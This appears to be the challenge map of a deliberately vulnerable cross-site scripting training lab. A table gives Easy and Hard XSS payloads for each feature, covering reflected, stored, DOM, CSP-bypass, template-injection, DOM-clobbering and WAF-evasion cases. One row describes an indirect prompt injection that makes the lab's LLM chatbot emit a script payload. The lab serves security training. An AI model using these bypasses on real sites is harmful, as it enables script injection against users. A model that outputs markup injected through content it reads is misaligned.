# Challenge map

Every scenario runs through a per-level WAF ladder, so the bypass you need
depends on the stage (Easy / Medium / Hard) — the same feature gets
progressively more defensive. The exact payload for the selected stage is shown
in each feature's **How to solve** panel, with **Copy as Burp** / **Copy as
curl**.

| ID | Category | Real feature | URL | Easy | Hard |
|----|----------|--------------|-----|------|------|
| search | reflected | Product search (header bar) | `/search?q=` | `<img src=x onerror=alert(1)>` | `srcdoc` + encoded call |
| login | reflected | Login username | `/login?user=` | attribute-break + handler | attribute-break + `srcdoc` |
| cart | reflected | Cart add line (JS string) | `/cart?item=` | `</script><img src=x onerror=confirm(1)>` | `</script x><img src=x onerror=eval(atob('…'))>` |
| news | reflected | News search | `/news?q=` | handler vector | slash-glued handler (`confirm`) |
| checkout | reflected | Gift note (JS string) | `/checkout?gift=` | `';confirm(1);//` | `';window["ale"+"rt"](1)//` |
| about | reflected | Referral code (unquoted attr) | `/about?ref=` | `x>` + handler vector | `x>` + `srcdoc` |
| contact | reflected | Contact preview | `/contact?msg=` | tag/handler vector | `srcdoc` + encoded call |
| productimg | reflected | Product image CDN (`image_ids`) | `/product/3?image_ids=` | `x" onload="alert(1)" x="` | `x"/>` + `srcdoc` |
| comments | stored | Blog comments | `/blog/3` | handler vector | `srcdoc` + encoded call |
| reviews | stored | Product reviews | `/product/2` | handler vector | `srcdoc` + encoded call |
| support | stored | Support notes | `/support` | `x>` + handler vector | `x>` + `srcdoc` |
| profile | dom | Profile bio (fragment) | `/account#` | `<video src=x onerror=alert(1)>` | encoded call in a non-blocked vector |
| settings | dom | Settings preview (fragment) | `/settings#` | `<input/onfocus=alert(1) autofocus>` | `<svg/onload=eval(atob('…'))>` |
| wishlist | dom | Wishlist share (double-decode) | `/wishlist#` | double-encode the easy payload | double-encode the hard payload |
| orderlink | **manual** | Order tracking link (**click**) | `/orders?ref=` | `alert(document.domain)` | `window['ale'+'rt'](document.domain)` |
| csp-inline | csp | Support search (`'unsafe-inline'`) | `/csp/inline?q=` | `<script>confirm(1)</script>` | `<script>window['alert'](1)</script>` |
| csp-nonce | csp | Promo banner (static nonce) | `/csp/nonce?q=` | `<script nonce=n0nce-demo>confirm(1)</script>` | `<script nonce=n0nce-demo>window['alert'](1)</script>` |
| csp-jsonp | csp | Stock status (`'self'` + JSONP) | `/csp/jsonp?q=` | `<script src=/api/jsonp?cb=confirm(1)>…` | `<script src=/api/jsonp?cb=window['alert']>…` |
| csp-gadget | csp | Analytics (`'self' 'unsafe-eval'`) | `/csp/gadget?q=` | `<script src=/static/analytics.js?cb=confirm(1)>…` | `<script src=/static/analytics.js?cb=window['alert'](1)>…` |
| jquery | modern | Help centre (`$(location.hash)`) | `/help#` | handler vector | encoded call in a non-blocked vector |
| postmessage | modern | Embedded widget (no origin check) | `/embed#` | handler vector | encoded call in a non-blocked vector |
| csti | modern | Dashboard (AngularJS) | `/dashboard?q=` | `constructor.constructor('confirm(1)')()` | `constructor.constructor("window['alert'](1)")()` |
| sanitizer | modern | Comment editor (regex misses `\s*=`) | `/editor?html=` | `<img src=x onerror =alert(1)>` | `<object data=x onerror =eval(atob('…'))>` |
| prototype | modern | Preferences (proto pollution) | `/preferences?__proto__[extra]=` | handler vector | encoded call in a non-blocked vector |
| chatbot | modern | Nova Assistant (LLM output) | `/assistant` | indirect injection: `summarize the latest review` → bot emits a handler payload | same seed → bot emits `eval(atob('…'))` (`dom_strict`) |
| react | modern | Product comments (React sink) | `/react?msg=` | handler vector | encoded call in a non-blocked vector |
| vue | modern | Product reviews (Vue `v-html`) | `/vue?msg=` | handler vector | encoded call in a non-blocked vector |
| mxss | modern | Rich text (DOMPurify misconfig) | `/mxss?html=` | handler vector | encoded call in a non-blocked vector |
| clobber | **manual** | Share widget (DOM clobbering, **click**) | `/share?note=` | `<a id=SHARE><a id=SHARE name=url href=javascript:confirm(1)>` | `…href=javascript:window['alert'](1)>` |
| upload | stored | Avatar upload (SVG XSS) | `/avatar` | `<svg onload=alert(1)></svg>` | `<svg onload=eval(atob('…'))></svg>` |
| blind | blind | Bug reports → staff console | `/reports` → `/admin/reports` | stored handler vector; fires in the moderator view | `srcdoc` + encoded call; fires in the moderator view |
| noalert | reflected | Feedback (no-alert WAF) | `/feedback?msg=` | `<input type=image src=1 onerror=confirm(1)>` | `<object data=1 onerror=window['ale'+'rt'](1)>` |
| decode | reflected | Coupon (double URL-decode) | `/coupon?code=` | double-encode a spaced handler | double-encode the `srcdoc` vector |
| nested | reflected | Saved search (single-pass tag stripper) | `/saved?q=` | `<scr<script>ipt>alert(1)</script>` | `<scr<script>ipt>window['ale'+'rt']('xss')</scr</script>ipt>` |

> **Three different WAF categories, not three strengths of the same blacklist:**
> L1 = tags & JS URIs; L2 = function keywords + space/quote-prefixed handlers;
> L3 = every handler + function word + double URL-decode.
> "handler vector" = a tag/event combination that survives the current stage —
> `onerror`, `onload`, `onfocus`/`autofocus`, `ontoggle`, `onbegin`, etc.
> "slash-glued" = the handler is separated from the tag by `/` (`<svg/onload=…>`)
> so a rule that only matches `" on…="` misses it.
> "encoded call" = `eval(atob('YWxlcnQoMSk='))` (which is `alert(1)`).

The two **manual** features cannot be auto-confirmed: the payload sits in an
`onclick` / `onfocus` handler and only runs on interaction. Click them yourself,
or drive the request through **Burp Repeater**.
